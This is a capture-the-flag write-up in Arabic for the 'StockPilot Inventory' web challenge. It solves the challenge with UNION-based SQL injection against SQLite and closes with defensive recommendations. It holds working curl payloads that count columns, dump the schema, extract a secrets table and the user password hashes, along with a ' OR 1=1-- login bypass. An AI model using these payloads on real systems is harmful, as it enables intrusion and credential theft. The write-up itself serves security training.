# StockPilot Inventory — UNION-based SQL Injection

| المعلومة | القيمة |
|---|---|
| **التصنيف** | Web |
| **الصعوبة** | سهل |
| **النقاط** | 150 |
| **الهدف** | http://18.185.109.103:8002/ |
| **العلم** | `MOI{un10n_b4s3d_sql1_pwn3d_th3_l0g1n}` |

## وصف التحدي
نظام مخازن **StockPilot** يمرّر مدخلات المستخدم مباشرةً إلى استعلام SQL في موضعين:
نموذج تسجيل الدخول `/login` وحقل البحث عن المنتجات `/search?q=`.
التلميح يذكر مسارين مستقلّين: **تجاوز التحقّق** (`' OR 1=1-- `) أو **استخراج البيانات** عبر `UNION`.

## الفكرة
اخترنا مسار `UNION` لأنه يصل إلى العلم مباشرةً بعدد طلبات أقل:
العلم ليس خلف تسجيل الدخول، بل مخزّن داخل جدول `secrets` في قاعدة البيانات،
فيكفي استخراجه من حقل البحث دون أي حساب.

قاعدة البيانات **SQLite** (تأكّد ذلك من وجود `sqlite_master` و`sqlite_sequence`)،
وجدول النتائج في الصفحة يعرض **5 أعمدة**: SKU / Product / Qty / Unit Price / Supplier —
لذلك يجب أن يكون عدد أعمدة `UNION SELECT` خمسة بالضبط.

## خطوات الحل

### 1) تأكيد الحقن وعدد الأعمدة
نستخدم قيمة بحث لا تطابق شيئًا (`zzz`) حتى تظهر صفوف الـ`UNION` وحدها:
```bash
curl -s "http://18.185.109.103:8002/search?q=zzz%27%20UNION%20SELECT%201,2,3,4,5--%20"
```
ظهرت الأرقام `1,2,3,4,5` داخل خلايا الجدول ⇒ الحقن يعمل والأعمدة خمسة.

### 2) استخراج مخطّط قاعدة البيانات
```bash
curl -s "http://18.185.109.103:8002/search?q=zzz%27%20UNION%20SELECT%20name,sql,3,4,5%20FROM%20sqlite_master--%20"
```
الجداول: `products` و **`secrets`** و `sqlite_sequence` و `users`.

ولقراءة تعريف الجداول كاملًا (السطور الجديدة تكسر خلايا HTML، فنستبدلها بمسافة):
```bash
curl -s "http://18.185.109.103:8002/search?q=zzz%27%20UNION%20SELECT%20replace(sql,char(10),%27%20%27),2,3,4,5%20FROM%20sqlite_master--%20"
```
```sql
CREATE TABLE secrets ( id INTEGER PRIMARY KEY AUTOINCREMENT, key TEXT NOT NULL, value TEXT NOT NULL )
CREATE TABLE users   ( id INTEGER PRIMARY KEY AUTOINCREMENT, username TEXT NOT NULL,
                       password_hash TEXT NOT NULL, full_name TEXT NOT NULL, role TEXT NOT NULL, email TEXT NOT NULL )
```

### 3) تفريغ جدول `secrets` — العلم هنا
```bash
curl -s "http://18.185.109.103:8002/search?q=zzz%27%20UNION%20SELECT%20key,value,3,4,5%20FROM%20secrets--%20"
```
| key | value |
|---|---|
| **FLAG** | **`MOI{un10n_b4s3d_sql1_pwn3d_th3_l0g1n}`** |
| app.version | StockPilot 4.2.1 |
| db.schema | 2024-11-rev7 |
| license.key | SPX-ENT-88213-7741-QWTZ |
| smtp.relay | mail.stockpilot.local:587 |

### 4) جدول المستخدمين (إثبات إضافي لخطورة الثغرة)
```bash
curl -s "http://18.185.109.103:8002/search?q=zzz%27%20UNION%20SELECT%20username,password_hash,3,4,role%20FROM%20users--%20"
```
`admin` (admin) و `jbauer` و `lchen` و `operator` (staff) ببصمات SHA-256 بلا ملح (unsalted).

### السكربت الجاهز
```bash
python solve.py
```
ينفّذ الخطوات 1→4 ويطبع العلم في آخر سطر (تم تشغيله والتحقّق من إخراجه).

> المسار البديل `' OR 1=1-- ` في `/login` يمنح دخولًا كأول مستخدم في الجدول (admin)،
> لكنه لا يعرض العلم لأنّ العلم في جدول `secrets` لا في لوحة التحكّم.

## العلم
```
MOI{un10n_b4s3d_sql1_pwn3d_th3_l0g1n}
```

## ملاحظة دفاعية
- استخدام **الاستعلامات المُعامَلية** (parameterized queries / prepared statements) بدل بناء SQL بدمج النصوص.
- مبدأ أقلّ صلاحية: حساب قاعدة البيانات الخاص بالتطبيق لا يجب أن يقرأ جداول الأسرار.
- عدم تخزين الأسرار (مفاتيح ترخيص، بيانات SMTP، أعلام) داخل نفس قاعدة بيانات التطبيق.
- تجزئة كلمات المرور بخوارزمية بطيئة مع ملح (bcrypt / scrypt / Argon2) بدل SHA-256 المجرّدة.
